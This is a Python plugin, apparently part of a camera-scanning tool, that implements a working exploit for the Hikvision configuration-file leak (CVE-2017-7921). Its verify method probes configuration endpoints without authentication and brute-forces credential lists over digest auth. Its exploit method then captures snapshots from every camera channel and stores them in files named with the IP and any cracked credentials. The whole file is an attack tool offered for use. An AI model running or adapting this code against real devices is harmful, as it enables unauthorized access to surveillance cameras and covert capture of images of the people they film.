"""Hikvision Configuration File Leak"""
import requests
from requests.auth import HTTPDigestAuth

from loguru import logger

from .base import POCTemplate


class HikvisionConfigLeak(POCTemplate):

    def __init__(self, config):
        super().__init__(config)
        self.name = self.get_file_name(__file__)
        self.product = config.product['hikvision']
        self.product_version = ''
        self.ref = "https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-7921"
        self.level = POCTemplate.level.high
        self.desc = """
        Hikvision cameras with configuration file disclosure.
        Some models allow unauthenticated access to config files.
        """

    def verify(self, ip, port=80):
        # Try unauthenticated access to config endpoints
        config_paths = [
            '/System/configurationFile',
            '/ISAPI/System/configurationFile',
            '/doc/page/login.asp',
            '/ISAPI/Security/userCheck',
        ]

        for path in config_paths:
            try:
                r = self.session.get(
                    url=f"http://{ip}:{port}{path}",
                    timeout=self.config.timeout,
                    verify=False
                )

                # Check if we got config data
                if r.status_code == 200:
                    # Check for config file content
                    if any(marker in r.text for marker in ['userName', 'password', 'admin', 'encrypted']):
                        return ip, str(port), self.product, '', '', f"{self.name}-unauth"

            except Exception as e:
                logger.debug(f"Config leak check error: {e}")

        # Try with credentials
        for user in self.config.users:
            for password in self.config.passwords:
                try:
                    # Try to access user list
                    r = self.session.get(
                        url=f"http://{ip}:{port}/ISAPI/Security/users",
                        auth=HTTPDigestAuth(user, password),
                        timeout=self.config.timeout,
                        verify=False
                    )

                    if r.status_code == 200 and ('userName' in r.text or 'user' in r.text.lower()):
                        return ip, str(port), self.product, str(user), str(password), self.name

                    # Try to access configuration
                    r2 = self.session.get(
                        url=f"http://{ip}:{port}/ISAPI/System/configurationFile",
                        auth=HTTPDigestAuth(user, password),
                        timeout=self.config.timeout,
                        verify=False
                    )

                    if r2.status_code == 200 and len(r2.content) > 100:
                        return ip, str(port), self.product, str(user), str(password), self.name

                except Exception as e:
                    logger.debug(f"Hikvision config check error: {e}")

        return None

    def exploit(self, results):
        ip, port, product, user, password, vul = results
        # Capture snapshot
        channels = 1
        try:
            if user and password:
                res = self.session.get(
                    f"http://{ip}:{port}/ISAPI/Image/channels",
                    auth=HTTPDigestAuth(user, password),
                    timeout=self.config.timeout,
                    verify=False
                )
                from xml.etree import ElementTree
                channels = len(ElementTree.fromstring(res.text))
        except Exception as e:
            logger.error(e)

        res_list = []
        for channel in range(1, channels + 1):
            url = f"http://{ip}:{port}/ISAPI/Streaming/channels/{channel}01/picture"
            img_file_name = f"{ip}-{port}-channel{channel}-{user or 'admin'}-{password or 'default'}.jpg"
            if user and password:
                res_list.append(
                    self._snapshot(url, img_file_name, auth=HTTPDigestAuth(user, password))
                )
            else:
                res_list.append(
                    self._snapshot(url, img_file_name)
                )
        return sum(res_list)


POCTemplate.register_poc(HikvisionConfigLeak)
